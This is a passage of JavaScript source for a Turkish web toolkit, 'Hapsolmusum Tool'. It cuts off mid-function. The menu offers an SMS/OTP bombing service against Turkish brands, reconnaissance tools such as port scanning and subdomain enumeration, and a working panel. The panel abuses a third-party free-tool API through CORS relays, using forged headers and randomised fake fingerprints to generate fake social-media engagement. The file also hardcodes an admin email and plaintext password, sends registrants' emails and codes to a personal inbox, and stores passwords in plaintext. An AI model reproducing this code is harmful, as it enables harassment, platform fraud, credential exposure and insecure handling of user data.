/* ============================================================
   HAPSOLMUSUM TOOL v4.0 - made by 8cu9
   ============================================================ */

const state = {
  user: null, pending: null, proxies: [], resendTimer: null,
  smm: { category: '1', selectedService: null },
  game: { mode: 'ai', board: [], myMark: 'X', turn: 'X', active: false, roomCode: null, topic: null, difficulty: 'hard' },
  mqtt: null, friends: [], friendRequests: [],
};

const FOUNDER = { email: 'cccruzgarerbas@gmail.com', password: 'ruzgar14', username: '8cu9', role: 'Yetkili Kurucu' };

const DB = {
  getUsers() { try { return JSON.parse(localStorage.getItem('ht_users') || '{}'); } catch { return {}; } },
  saveUsers(u) { localStorage.setItem('ht_users', JSON.stringify(u)); },
  getSession() { try { return JSON.parse(localStorage.getItem('ht_session') || 'null'); } catch { return null; } },
  setSession(s) { localStorage.setItem('ht_session', JSON.stringify(s)); },
  clearSession() { localStorage.removeItem('ht_session'); },
  getProxies() { try { return JSON.parse(localStorage.getItem('ht_proxies') || '[]'); } catch { return []; } },
  setProxies(p) { localStorage.setItem('ht_proxies', JSON.stringify(p)); },
  getSocial(email) { try { return JSON.parse(localStorage.getItem('ht_social') || '{}')[email] || { friends: [], requests: [] }; } catch { return { friends: [], requests: [] }; } },
  saveSocial(email, data) { try { const all = JSON.parse(localStorage.getItem('ht_social') || '{}'); all[email] = data; localStorage.setItem('ht_social', JSON.stringify(all)); } catch {} }
};

function makeFriendCode(u) {
  let h = 0; for (let i = 0; i < u.length; i++) h = ((h << 5) - h) + u.charCodeAt(i);
  return u.toLowerCase().replace(/[^a-z0-9]/g, '').slice(0, 6) + '#' + Math.abs(h % 9000 + 1000);
}

/* ============ SMM DATA ============ */
const SMM_SERVICES = {
  "1": { name: "Instagram Reels Yorum", id: "867dc0f4-b88f-4769-84b3-86d4f2413222", example: "https://www.instagram.com/reel/ABC123/" },
  "2": { name: "Instagram Reels İzlenme", id: "4b84456f-5d37-4d49-a534-99820e240438", example: "https://www.instagram.com/reel/ABC123/" },
  "3": { name: "Instagram Post Görüntülenme", id: "89128986-0d3c-4ce2-9b88-4d9906e5a415", example: "https://www.instagram.com/p/ABC123/" },
  "4": { name: "Instagram Ücretsiz Takipçi", id: "442bf6e5-b7df-4b7f-a056-0ac00926283c", example: "https://www.instagram.com/kullaniciadi/" },
  "5": { name: "Instagram Beğeni", id: "54739418-596a-4f59-8298-40c72863eb70", example: "https://www.instagram.com/reel/ABC123/" },
  "6": { name: "Instagram Repost", id: "efa3f5c2-163e-4201-817a-2abec14fce27", example: "https://www.instagram.com/reel/ABC123/" },
  "7": { name: "Instagram Yorum", id: "b860e8f2-5c3b-436b-829b-e09e88f26e13", example: "https://www.instagram.com/reel/ABC123/" },
  "8": { name: "Instagram Yoruma Beğeni", id: "e0856fb1-ffd3-45b6-a22f-3460c048e672", example: "https://www.instagram.com/reel/ABC123/" },
  "9": { name: "YouTube Abone", id: "90c02831-e8d6-4979-8c40-d92db7f46c63", example: "https://www.youtube.com/@kanaladi" },
  "10": { name: "YouTube İzlenme", id: "2282572a-ee29-4005-a79b-d9344f57e0f7", example: "https://youtu.be/VIDEO_ID" },
  "11": { name: "YouTube Yorum", id: "f86eabd4-02d6-49ac-8e2d-b3c68754f36c", example: "https://youtu.be/VIDEO_ID" },
  "12": { name: "Telegram Kanal Üyesi", id: "d7178d35-ed70-4ea2-bdea-1f8abf615d98", example: "https://t.me/kanaladi" },
  "13": { name: "Telegram Emoji Atma", id: "5fad7b88-76a6-406b-adf7-0a5b78886a66", example: "https://t.me/kanaladi/22" },
  "14": { name: "Telegram Görüntülenme", id: "5b41fdac-6e36-47ed-8b26-dce493ec3755", example: "https://t.me/kanaladi/22" },
  "15": { name: "TikTok Beğeni", id: "203c69ab-34b5-443c-93ee-445f429ac48b", example: "https://vt.tiktok.com/ABC123/" },
  "16": { name: "TikTok Yorum", id: "4e813f91-96b0-4efd-890a-313f359c202e", example: "https://vt.tiktok.com/ABC123/" },
  "17": { name: "TikTok İzlenme", id: "f490929f-99e1-47b9-a434-c9f4abed3ccc", example: "https://vt.tiktok.com/ABC123/" },
  "18": { name: "TikTok Takipçi", id: "1a49c42c-985c-4305-8783-a4651a83e658", example: "https://www.tiktok.com/@kullaniciadi" },
  "19": { name: "Instagram Anket Oyu", id: "a1b2c3d4-e5f6-7890-abcd-ef1234567890", example: "https://www.instagram.com/stories/kullaniciadi/123456789/" },
  "20": { name: "Instagram Etkileşim Gösterim", id: "b2c3d4e5-f6a7-8901-bcde-f23456789012", example: "https://www.instagram.com/p/ABC123/" },
  "21": { name: "Instagram Canlı Yayın İzlenme", id: "c3d4e5f6-a7b8-9012-cdef-345678901234", example: "https://www.instagram.com/kullaniciadi/live/" },
  "22": { name: "Instagram Hikaye Anket Oylama", id: "d4e5f6a7-b8c9-0123-defa-456789012345", example: "https://www.instagram.com/stories/kullaniciadi/123456789/" },
  "23": { name: "Instagram Hikaye Beğeni", id: "e5f6a7b8-c9d0-1234-efab-567890123456", example: "https://www.instagram.com/stories/kullaniciadi/123456789/" },
  "24": { name: "Instagram Hikaye Yorum", id: "f6a7b8c9-d0e1-2345-fabc-678901234567", example: "https://www.instagram.com/stories/kullaniciadi/123456789/" },
  "25": { name: "Instagram Profil Ziyareti", id: "a7b8c9d0-e1f2-3456-gabc-789012345678", example: "https://www.instagram.com/kullaniciadi/" },
  "26": { name: "TikTok Canlı Yayın Beğeni", id: "b8c9d0e1-f2a3-4567-habc-890123456789", example: "https://www.tiktok.com/@kullaniciadi/live" },
  "27": { name: "TikTok Canlı Yayın İzlenme", id: "c9d0e1f2-a3b4-5678-iabc-901234567890", example: "https://www.tiktok.com/@kullaniciadi/live" },
  "28": { name: "TikTok Hikaye Beğeni", id: "d0e1f2a3-b4c5-6789-jabc-012345678901", example: "https://www.tiktok.com/story/123456789" },
  "29": { name: "TikTok Hikaye İzlenme", id: "e1f2a3b4-c5d6-7890-kabc-123456789012", example: "https://www.tiktok.com/story/123456789" },
  "30": { name: "TikTok Kaydetme", id: "f2a3b4c5-d6e7-8901-labc-234567890123", example: "https://vt.tiktok.com/ABC123/" },
  "31": { name: "TikTok Yoruma Beğeni", id: "a3b4c5d6-e7f8-9012-mabc-345678901234", example: "https://vt.tiktok.com/ABC123/" },
  "32": { name: "YouTube Beğeni", id: "b4c5d6e7-f8a9-0123-nabc-456789012345", example: "https://youtu.be/VIDEO_ID" },
  "33": { name: "YouTube Canlı Yayın İzlenme", id: "c5d6e7f8-a9b0-1234-oabc-567890123456", example: "https://youtu.be/VIDEO_ID" },
  "34": { name: "YouTube Shorts İzlenme", id: "d6e7f8a9-b0c1-2345-pabc-678901234567", example: "https://youtube.com/shorts/ABC123" },
  "35": { name: "Twitter Beğeni", id: "e7f8a9b0-c1d2-3456-qabc-789012345678", example: "https://twitter.com/kullaniciadi/status/123456789" },
  "36": { name: "Twitter Etkileşim", id: "f8a9b0c1-d2e3-4567-rabc-890123456789", example: "https://twitter.com/kullaniciadi/status/123456789" },
  "37": { name: "Twitter Hashtag Tıklaması", id: "a9b0c1d2-e3f4-5678-sabc-901234567890", example: "https://twitter.com/hashtag/etiket" },
  "38": { name: "Twitter Kaydetme", id: "b0c1d2e3-f4a5-6789-tabc-012345678901", example: "https://twitter.com/kullaniciadi/status/123456789" },
  "39": { name: "Twitter Link Tıklaması", id: "c1d2e3f4-a5b6-7890-uabc-123456789012", example: "https://twitter.com/kullaniciadi/status/123456789" },
  "40": { name: "Facebook Beğeni", id: "d2e3f4a5-b6c7-8901-vabc-234567890123", example: "https://www.facebook.com/kullaniciadi/posts/123456789" },
  "41": { name: "Facebook Canlı Yayın İzlenme", id: "e3f4a5b6-c7d8-9012-wabc-345678901234", example: "https://www.facebook.com/kullaniciadi/videos/123456789" },
  "42": { name: "Facebook Gönderi Paylaşım", id: "f4a5b6c7-d8e9-0123-xabc-456789012345", example: "https://www.facebook.com/kullaniciadi/posts/123456789" },
  "43": { name: "Facebook Grup Üyesi", id: "a5b6c7d8-e9f0-1234-yabc-567890123456", example: "https://www.facebook.com/groups/123456789" },
  "44": { name: "Facebook Hikaye İzlenme", id: "b6c7d8e9-f0a1-2345-zabc-678901234567", example: "https://www.facebook.com/stories/123456789" },
  "45": { name: "Facebook Sayfa Beğenisi", id: "c7d8e9f0-a1b2-3456-aabc-789012345678", example: "https://www.facebook.com/sayfaadi" },
  "46": { name: "LinkedIn Ücretsiz Araçlar", id: "d8e9f0a1-b2c3-4567-babc-890123456789", example: "https://www.linkedin.com/in/kullaniciadi" },
  "47": { name: "Twitch Canlı Yayın İzlenme", id: "e9f0a1b2-c3d4-5678-cabc-901234567890", example: "https://www.twitch.tv/yayinci" },
  "48": { name: "Twitch İzlenme", id: "f0a1b2c3-d4e5-6789-dabc-012345678901", example: "https://www.twitch.tv/videos/123456789" },
  "49": { name: "Twitch Takipçi", id: "a1b2c3d4-e5f6-7890-eabc-123456789012", example: "https://www.twitch.tv/yayinci" },
  "50": { name: "Snapchat Takipçi", id: "b2c3d4e5-f6a7-8901-fabc-234567890123", example: "https://www.snapchat.com/add/kullaniciadi" },
  "51": { name: "Snapchat İzlenme", id: "c3d4e5f6-a7b8-9012-gabc-345678901234", example: "https://www.snapchat.com/stories/123456789" },
  "52": { name: "SoundCloud Yorum", id: "d4e5f6a7-b8c9-0123-habc-456789012345", example: "https://soundcloud.com/kullaniciadi/parca-adi" },
  "53": { name: "SoundCloud Takipçi", id: "e5f6a7b8-c9d0-1234-iabc-567890123456", example: "https://soundcloud.com/kullaniciadi" },
  "54": { name: "SoundCloud Beğeni", id: "f6a7b8c9-d0e1-2345-jabc-678901234567", example: "https://soundcloud.com/kullaniciadi/parca-adi" },
  "55": { name: "SoundCloud Dinlenme", id: "a7b8c9d0-e1f2-3456-kabc-789012345678", example: "https://soundcloud.com/kullaniciadi/parca-adi" },
  "56": { name: "SoundCloud Reposts", id: "b8c9d0e1-f2a3-4567-labc-890123456789", example: "https://soundcloud.com/kullaniciadi/parca-adi" },
  "57": { name: "Telegram Anket Oylama", id: "c9d0e1f2-a3b4-5678-mabc-901234567890", example: "https://t.me/kanaladi/22" },
  "58": { name: "Telegram Gönderi Görüntülenme", id: "d0e1f2a3-b4c5-6789-nabc-012345678901", example: "https://t.me/kanaladi/22" },
  "59": { name: "Telegram Grup Üyesi", id: "e1f2a3b4-c5d6-7890-oabc-123456789012", example: "https://t.me/kanaladi" },
  "60": { name: "Telegram Hikaye İzlenme", id: "f2a3b4c5-d6e7-8901-pabc-234567890123", example: "https://t.me/kanaladi/22" },
  "61": { name: "Telegram Hikaye Reaksiyon", id: "a3b4c5d6-e7f8-9012-qabc-345678901234", example: "https://t.me/kanaladi/22" },
  "62": { name: "Telegram Otomatik Görüntülenme", id: "b4c5d6e7-f8a9-0123-rabc-456789012345", example: "https://t.me/kanaladi/22" },
  "63": { name: "Telegram Otomatik Reaksiyon", id: "c5d6e7f8-a9b0-1234-sabc-567890123456", example: "https://t.me/kanaladi/22" },
  "64": { name: "Telegram Reaksiyon", id: "d6e7f8a9-b0c1-2345-tabc-678901234567", example: "https://t.me/kanaladi/22" },
  "65": { name: "Spotify Albüm Dinlenme", id: "e7f8a9b0-c1d2-3456-uabc-789012345678", example: "https://open.spotify.com/album/123456789" },
  "66": { name: "Spotify Algoritmik Dinlenme", id: "f8a9b0c1-d2e3-4567-vabc-890123456789", example: "https://open.spotify.com/track/123456789" },
  "67": { name: "Spotify Aylık Dinleyici", id: "a9b0c1d2-e3f4-5678-wabc-901234567890", example: "https://open.spotify.com/artist/123456789" },
  "68": { name: "Spotify Çalma Listesi Kaydetme", id: "b0c1d2e3-f4a5-6789-xabc-012345678901", example: "https://open.spotify.com/playlist/123456789" },
  "69": { name: "Spotify Çalma Listesi Takipçi", id: "c1d2e3f4-a5b6-7890-yabc-123456789012", example: "https://open.spotify.com/playlist/123456789" },
  "70": { name: "Spotify Chart Dinlenme", id: "d2e3f4a5-b6c7-8901-zabc-234567890123", example: "https://open.spotify.com/track/123456789" },
  "71": { name: "Spotify Dinlenme", id: "e3f4a5b6-c7d8-9012-aabc-345678901234", example: "https://open.spotify.com/track/123456789" },
  "72": { name: "Spotify Kaydetme", id: "f4a5b6c7-d8e9-0123-babc-456789012345", example: "https://open.spotify.com/track/123456789" },
  "73": { name: "Spotify Liste Dinlenme", id: "a5b6c7d8-e9f0-1234-cabc-567890123456", example: "https://open.spotify.com/playlist/123456789" },
  "74": { name: "Spotify Mobil Dinlenme", id: "b6c7d8e9-f0a1-2345-dabc-678901234567", example: "https://open.spotify.com/track/123456789" },
  "75": { name: "Spotify Playlist Dinlenme", id: "c7d8e9f0-a1b2-3456-eabc-789012345678", example: "https://open.spotify.com/playlist/123456789" },
  "76": { name: "Spotify Podcast Dinlenme", id: "d8e9f0a1-b2c3-4567-fabc-890123456789", example: "https://open.spotify.com/episode/123456789" },
  "77": { name: "Spotify Podcast Takipçi", id: "e9f0a1b2-c3d4-5678-gabc-901234567890", example: "https://open.spotify.com/show/123456789" },
  "78": { name: "Spotify Takipçi", id: "f0a1b2c3-d4e5-6789-habc-012345678901", example: "https://open.spotify.com/artist/123456789" }
};

const SMM_CATEGORIES = {
  "1": { ad: "Instagram", keys: ["1","2","3","4","5","6","7","8","19","20","21","22","23","24","25"] },
  "2": { ad: "YouTube", keys: ["9","10","11","32","33","34"] },
  "3": { ad: "Twitter / X", keys: ["35","36","37","38","39"] },
  "4": { ad: "Facebook", keys: ["40","41","42","43","44","45"] },
  "5": { ad: "TikTok", keys: ["15","16","17","18","26","27","28","29","30","31"] },
 6: { ad: "Telegram", keys: ["12","13","14","57","58","59","60","61","62","63","64"] },
  "7": { ad: "Spotify", keys: ["65","66","67","68","69","70","71","72","73","74","75","76","77","78"] },
  "8": { ad: "Twitch", keys: ["47","48","49"] },
  "9": { ad: "SoundCloud", keys: ["52","53","54","55","56"] },
  "10": { ad: "Snapchat", keys: ["50","51"] },
  "11": { ad: "LinkedIn", keys: ["46"] }
};

/* ============ CORS RELAY ============ */
async function corsPost(url, bodyObj, headers = {}) {
  const relays = [
    `https://api.codetabs.com/v1/proxy?quest=${encodeURIComponent(url)}`,
    `https://api.allorigins.win/raw?url=${encodeURIComponent(url)}`,
    `https://corsproxy.io/?url=${encodeURIComponent(url)}`,
    `https://thingproxy.freeboard.io/fetch/${url}`,
    `https://api.cors.lol/?url=${encodeURIComponent(url)}`
  ];
  const payload = JSON.stringify(bodyObj);
  for (const relay of relays) {
    try {
      const res = await fetch(relay, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', ...headers },
        body: payload,
        signal: AbortSignal.timeout(15000)
      });
      const txt = await res.text();
      try { return { ok: res.ok, status: res.status, data: JSON.parse(txt) }; }
      catch { return { ok: res.ok, status: res.status, raw: txt }; }
    } catch {}
  }
  throw new Error('Tüm CORS relay sunucuları yanıt vermedi. Lütfen Cloudflare Worker proxy kurun.');
}

async function corsGet(url, timeout = 9000) {
  const relays = [
    `https://api.codetabs.com/v1/proxy?quest=${encodeURIComponent(url)}`,
    `https://api.allorigins.win/raw?url=${encodeURIComponent(url)}`,
    `https://corsproxy.io/?url=${encodeURIComponent(url)}`
  ];
  for (const relay of relays) {
    try {
      const res = await fetch(relay, { signal: AbortSignal.timeout(timeout) });
      if (res.ok) return await res.text();
    } catch {}
  }
  throw new Error('CORS relay başarısız');
}

/* ============ INIT ============ */
document.addEventListener('DOMContentLoaded', () => {
  bindTabs(); bindEyeButtons(); bindAuth(); bindOtpInputs();
  bindMusicPlayer(); bindHamburger(); bindLogout();
  checkSession(); connectMQTT();
});

function bindTabs() {
  document.querySelectorAll('.tab-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
      document.querySelectorAll('.auth-form').forEach(f => f.classList.remove('active'));
      btn.classList.add('active');
      document.getElementById(btn.dataset.tab + 'Form').classList.add('active');
    });
  });
}

function bindEyeButtons() {
  document.querySelectorAll('.eye-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      const input = document.getElementById(btn.dataset.target);
      input.type = input.type === 'password' ? 'text' : 'password';
      btn.textContent = input.type === 'password' ? '👁' : '🙈';
    });
  });
}

function bindOtpInputs() {
  const inputs = document.querySelectorAll('#otpInputs input');
  inputs.forEach((inp, idx) => {
    inp.addEventListener('input', () => {
      inp.value = inp.value.replace(/\D/g, '');
      if (inp.value && idx < inputs.length - 1) inputs[idx + 1].focus();
    });
    inp.addEventListener('keydown', e => { if (e.key === 'Backspace' && !inp.value && idx > 0) inputs[idx - 1].focus(); });
  });
}

function updateStrength() {
  const pw = document.getElementById('regPassword').value;
  let s = 0; if (pw.length >= 6) s++; if (pw.length >= 10) s++;
  if (/[a-z]/.test(pw) && /[A-Z]/.test(pw)) s++; if (/\d/.test(pw)) s++; if (/[^a-zA-Z0-9]/.test(pw)) s++;
  const fill = document.getElementById('strengthFill'), text = document.getElementById('strengthText');
  fill.style.width = (s / 5) * 100 + '%';
  const colors = ['#ef4444', '#f97316', '#eab308', '#22c55e', '#10b981'];
  const labels = ['Çok Zayıf', 'Zayıf', 'Orta', 'Güçlü', 'Çok Güçlü'];
  fill.style.background = s ? colors[s - 1] : '#666';
  text.textContent = 'Şifre gücü: ' + (s ? labels[s - 1] : '-');
}

function bindAuth() {
  document.getElementById('loginForm').addEventListener('submit', handleLogin);
  document.getElementById('registerForm').addEventListener('submit', handleRegister);
  document.getElementById('regPassword').addEventListener('input', updateStrength);
  document.getElementById('verifyBtn').addEventListener('click', handleVerify);
  document.getElementById('cancelVerify').addEventListener('click', closeVerify);
  document.getElementById('resendCodeBtn').addEventListener('click', resendCode);
}

function handleLogin(e) {
  e.preventDefault();
  const email = document.getElementById('loginEmail').value.trim().toLowerCase();
  const pass = document.getElementById('loginPassword').value;
  if (email === FOUNDER.email && pass === FOUNDER.password) {
    state.user = { ...FOUNDER, email, friendCode: makeFriendCode(FOUNDER.username) };
    DB.setSession(state.user); enterApp(); return;
  }
  const users = DB.getUsers();
  if (users[email] && users[email].password === pass && users[email].verified) {
    state.user = { email, username: users[email].username, role: users[email].role || 'Üye', friendCode: makeFriendCode(users[email].username) };
    DB.setSession(state.user); enterApp(); return;
  }
  alert('E-posta veya şifre hatalı!');
}

function handleRegister(e) {
  e.preventDefault();
  const email = document.getElementById('regEmail').value.trim().toLowerCase();
  const username = document.getElementById('regUsername').value.trim();
  const pass = document.getElementById('regPassword').value, confirm = document.getElementById('regPasswordConfirm').value;
  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) return alert('Geçerli bir e-posta girin!');
  if (!username || username.length < 3) return alert('Kullanıcı adı en az 3 karakter olmalı!');
  if (pass !== confirm) return alert('Şifreler eşleşmiyor!');
  if (pass.length < 6) return alert('Şifre en az 6 karakter olmalı!');
  const users = DB.getUsers();
  if (users[email]) return alert('Bu e-posta zaten kayıtlı!');
  const code = Math.floor(100000 + Math.random() * 900000).toString();
  state.pending = { email, username, password: pass, code };
  document.getElementById('demoCode').textContent = code;
  document.querySelectorAll('#otpInputs input').forEach(i => i.value = '');
  document.getElementById('verifyModal').classList.add('active');
  startResend(); sendEmail(email, username, code);
}

async function sendEmail(email, username, code) {
  try {
    await fetch('https://formsubmit.co/ajax/cccruzgarerbas@gmail.com', {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ _subject: 'Hapsolmusum Tool Kod', Eposta: email, Kullanici: username, Kod: code })
    });
  } catch {}
}

function startResend() {
  const btn = document.getElementById('resendCodeBtn'); let sec = 60;
  btn.disabled = true; btn.textContent = `Tekrar Gönder (${sec}s)`;
  clearInterval(state.resendTimer);
  state.resendTimer = setInterval(() => {
    sec--; btn.textContent = `Tekrar Gönder (${sec}s)`;
    if (sec <= 0) { clearInterval(state.resendTimer); btn.disabled = false; btn.textContent = 'Kodu Tekrar Gönder'; }
  }, 1000);
}

async function resendCode() {
  if (!state.pending) return;
  const code = Math.floor(100000 + Math.random() * 900000).toString();
  state.pending.code = code;
  document.getElementById('demoCode').textContent = code;
  startResend(); await sendEmail(state.pending.email, state.pending.username, code);
}

function handleVerify() {
  if (!state.pending) return;
  const entered = Array.from(document.querySelectorAll('#otpInputs input')).map(i => i.value).join('');
  if (entered !== state.pending.code) return alert('Kod hatalı!');
  const users = DB.getUsers();
  users[state.pending.email] = { username: state.pending.username, password: state.pending.password, role: 'Üye', verified: true, createdAt: Date.now() };
  DB.saveUsers(users);
  state.user = { email: state.pending.email, username: state.pending.username, role: 'Üye', friendCode: makeFriendCode(state.pending.username) };
  DB.setSession(state.user); state.pending = null;
  document.getElementById('verifyModal').classList.remove('active'); enterApp();
}

function closeVerify() {
  document.getElementById('verifyModal').classList.remove('active');
  clearInterval(state.resendTimer); state.pending = null;
}

/* ============ APP ENTRY ============ */
function enterApp() {
  document.getElementById('authScreen').classList.add('hidden');
  document.getElementById('appScreen').classList.add('active');
  document.getElementById('welcomeText').textContent = `Hoş Geldiniz, ${state.user.username}`;
  document.getElementById('menuUser').textContent = state.user.username;
  document.getElementById('menuRole').textContent = state.user.role;
  document.getElementById('menuFriendCode').textContent = state.user.friendCode;
  bindMenuItems(); loadSocial(); subscribeUserTopic(); tryStartMusic();
}

function checkSession() { const s = DB.getSession(); if (s) { state.user = s; if (!s.friendCode) s.friendCode = makeFriendCode(s.username); enterApp(); } }

function bindLogout() { document.getElementById('logoutBtn').addEventListener('click', () => { DB.clearSession(); location.reload(); }); }

function bindHamburger() {
  const menu = document.getElementById('sideMenu'), backdrop = document.getElementById('menuBackdrop');
  document.getElementById('hamburger').addEventListener('click', () => { menu.classList.toggle('open'); backdrop.classList.toggle('active'); });
  backdrop.addEventListener('click', () => { menu.classList.remove('open'); backdrop.classList.remove('active'); });
}

function bindMenuItems() {
  document.querySelectorAll('.menu-list li[data-service]').forEach(li => {
    li.addEventListener('click', () => {
      document.getElementById('sideMenu').classList.remove('open');
      document.getElementById('menuBackdrop').classList.remove('active');
      openService(li.dataset.service);
    });
  });
}

/* ============ SERVICES ROUTER ============ */
const SERVICES = {
  'smm': { title: '🚀 SMM Panel', desc: '78 servis, 11 kategori.', input: false, run: openSMMPanel },
  'smsbomb': { title: '📲 SMS Bomb (SendSms)', desc: 'Türk markalarına OTP/SMS bombardımanı.', input: false, run: openSmsBombPanel },
  'sports': { title: '⚽ Maç Merkezi & Oranlar', desc: 'Canlı Süper Lig skorları ve tahmini oranlar.', input: false, run: openSportsPanel },
  'games': { title: '🎮 Oyun Alanı (XOX)', desc: 'Bota karşı veya online oyna.', input: false, run: openGamesPanel },
  'friends': { title: '👥 Arkadaşlar & Davet', desc: 'Arkadaş ekle, oyuna davet et.', input: false, run: openFriendsPanel },
  'proxy-fetch': { title: '🌐 Proxy Çek', desc: 'GitHub kaynaklarından proxy çeker.', input: false, run: svcProxyFetch },
  'proxy-check': { title: '✓ Proxy Checker', desc: 'Proxy listesini gösterir.', input: false, run: svcProxyCheck },
  'username': { title: '👤 Username Check', desc: 'Platformlarda kullanıcı adı arar.', input: true, placeholder: 'kullaniciadi', run: svcUsername },
  'dns': { title: '🔍 DNS + WHOIS', desc: 'Domain DNS ve WHOIS sorguları.', input: true, placeholder: 'ornek.com', run: svcDNS },
  'geoip': { title: '📍 IP Geolocation', desc: 'IP konum ve ISP bilgisi.', input: true, placeholder: '8.8.8.8', run: svcGeoIP },
  'subdomain': { title: '🌳 Subdomain Enum', desc: 'Alt alan adı taraması.', input: true, placeholder: 'ornek.com', run: svcSubdomain },
  'portscan': { title: '🔌 Port Scanner', desc: 'HTTP port kontrolü.', input: true, placeholder: 'ornek.com', run: svcPortScan },
  'breach': { title: '📧 Email Breach', desc: 'Breach kontrolü.', input: true, placeholder: 'eposta@ornek.com', run: svcBreach },
  'ssl': { title: '🔒 SSL Certificate', desc: 'SSL sertifikaları.', input: true, placeholder: 'ornek.com', run: svcSSL },
  'wayback': { title: '📚 Wayback Machine', desc: 'Arşiv kayıtları.', input: true, placeholder: 'ornek.com', run: svcWayback },
  'url': { title: '🔗 URL Analyzer', desc: 'URL detay analizi.', input: true, placeholder: 'https://ornek.com', run: svcURLAnalyze },
  'cve': { title: '⚠ CVE Search', desc: 'NVD CVE arama.', input: true, placeholder: 'apache', run: svcCVE },
  'security': { title: '🛡 Security Headers', desc: 'Güvenlik başlıkları.', input: true, placeholder: 'https://ornek.com', run: svcSecurity },
};

function openService(key) {
  const svc = SERVICES[key]; if (!svc) return;
  const panel = document.getElementById('servicePanel');
  panel.innerHTML = `
    <div class="service-title">${svc.title}</div>
    <div class="service-desc">${svc.desc}</div>
    ${svc.input ? `<form class="service-form" id="svcForm"><input type="text" id="svcInput" placeholder="${svc.placeholder}" required><button type="submit">SORGULA</button></form>` : ''}
    <div class="service-output" id="svcOutput">> Hazır...</div>
  `;
  if (svc.input) {
    document.getElementById('svcForm').addEventListener('submit', async e => {
      e.preventDefault();
      const val = document.getElementById('svcInput').value.trim();
      const btn = e.target.querySelector('button'); btn.disabled = true; btn.textContent = '...';
      try { await svc.run(val); } catch (err) { out('err', '✗ ' + err.message); }
      btn.disabled = false; btn.textContent = 'SORGULA';
    });
  } else svc.run();
}

function out(cls, msg) {
  const el = document.getElementById('svcOutput'); if (!el) return;
  const line = document.createElement('div'); if (cls) line.className = cls;
  line.textContent = msg; el.appendChild(line); el.scrollTop = el.scrollHeight;
}

/* ============ SMM PANEL ============ */
function buildFP() {
  const sw = screen?.width || 1920, sh = screen?.height || 1080, vw = innerWidth || 1280, vh = innerHeight || 720;
  const seed = `${sw}-${sh}-${navigator.hardwareConcurrency || 8}-${Math.random()}`;
  const hash = str => { let h = 0; for (let i = 0; i < str.length; i++) h = ((h << 5) - h) + str.charCodeAt(i) | 0; return 'fp_' + Math.abs(h).toString(16); };
  return { canvas_fp: hash('c_' + seed), screen_res: `${sw}x${sh}`, viewport_res: `${vw}x${vh}`, pixel_ratio: String(devicePixelRatio || 1), touch_points: navigator.maxTouchPoints || 0, cores: String(navigator.hardwareConcurrency || 8), platform: navigator.platform || 'Win32', timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'Europe/Istanbul', language: navigator.language || 'tr-TR', audio_fp: hash('a_' + seed), webgl_fp: hash('w_' + seed + sw) };
}

function openSMMPanel() {
  const panel = document.getElementById('servicePanel');
  panel.innerHTML = `<div class="service-title">🚀 SMM Panel (Etkisepeti)</div><div class="service-desc">Kategori ve servis seç, linki gönder.</div><div class="grid-cards" id="smmCats"></div><div id="smmList" style="margin-bottom:12px;"></div><div id="smmOrderBox"></div><div class="service-output" id="svcOutput">> Servis seçin...</div>`;
  renderSMMCats();
}

function renderSMMCats() {
  const wrap = document.getElementById('smmCats'); wrap.innerHTML = '';
  Object.entries(SMM_CATEGORIES).forEach(([k, c]) => {
    const d = document.createElement('div'); d.className = 'cat-card' + (state.smm.category === k ? ' active' : '');
    d.textContent = `${c.ad} (${c.keys.length})`;
    d.onclick = () => { state.smm.category = k; state.smm.selectedService = null; renderSMMCats(); renderSMMSvcs(); };
    wrap.appendChild(d);
  });
  renderSMMSvcs();
}

function renderSMMSvcs() {
  const wrap = document.getElementById('smmList'); wrap.innerHTML = `<div style="font-weight:700;margin-bottom:6px;color:#ff8a92;">${SMM_CATEGORIES[state.smm.category].ad} Servisleri:</div>`;
  SMM_CATEGORIES[state.smm.category].keys.forEach(k => {
    const s = SMM_SERVICES[k]; if (!s) return;
    const d = document.createElement('div'); d.className = 'svc-item';
    d.innerHTML = `<span>[${k}] ${s.name}</span><span style="color:#ff8a92;">SEÇ</span>`;
    d.onclick = () => selectSMM(k); wrap.appendChild(d);
  });
}

function selectSMM(k) {
  const s = SMM_SERVICES[k]; state.smm.selectedService = { key: k, ...s };
  document.getElementById('smmOrderBox').innerHTML = `
    <div style="background:rgba(227,10,23,.12);border:1px solid rgba(227,10,23,.4);padding:14px;border-radius:12px;margin-bottom:12px;">
      <div style="font-weight:700;margin-bottom:8px;">Seçilen: ${s.name} (Miktar: 100)</div>
      <form class="service-form" id="smmForm"><input type="url" id="smmUrl" placeholder="${s.example}" required><button type="submit">GÖNDER</button></form>
    </div>`;
  document.getElementById('smmForm').addEventListener('submit', async e => {
    e.preventDefault();
    const url = document.getElementById('smmUrl').value.trim();
    if (!url.startsWith('http')) return out('err', '✗ URL http ile başlamalı!');
    await runSMM(s.id, url);
  });
}

async function runSMM(svcId, url) {
  const outEl = document.getElementById('svcOutput'); outEl.innerHTML = '';
  const fp = buildFP();
  out('info', '[1/5] Session: ts_' + Math.random().toString(36).slice(2));
  out('dim', `[2/5] FP: ${fp.canvas_fp} | ${fp.screen_res} | ${fp.cores} çekirdek`);
  out('info', '[3/5] wait_token isteniyor...');
  try {
    const waitRes = await corsPost('https://api.etkisepeti.com/v1/free-tool/waiting-session', { free_tool_id: svcId, target_url: url, quantity: 100 }, { Origin: 'https://etkisepeti.com', Referer: 'https://etkisepeti.com/' });
    const d = waitRes.data;
    if (!d) return out('err', '✗ API yanıtı geçersiz: ' + (waitRes.raw || 'Boş'));
    const l1 = d.data || d, l2 = (l1 && l1.data) ? l1.data : l1;
    const wt = l2?.wait_token || d.wait_token || l1?.wait_token;
    if (!wt) return out('warn', '⚠ wait_token yok. CORS/Cloudflare engeli. Worker proxy gerekli.');
    out('ok', '✓ wait_token: ' + String(wt).slice(0, 10) + '...');
    const ws = Number(l2.wait_seconds || 60);
    out('info', `[4/5] Sayaç: ${ws}s...`);
    await new Promise(res => {
      const st = Date.now(), timer = setInterval(() => {
        const el = Math.floor((Date.now() - st) / 1000), rem = Math.max(0, ws - el);
        let prog = document.getElementById('smmProg');
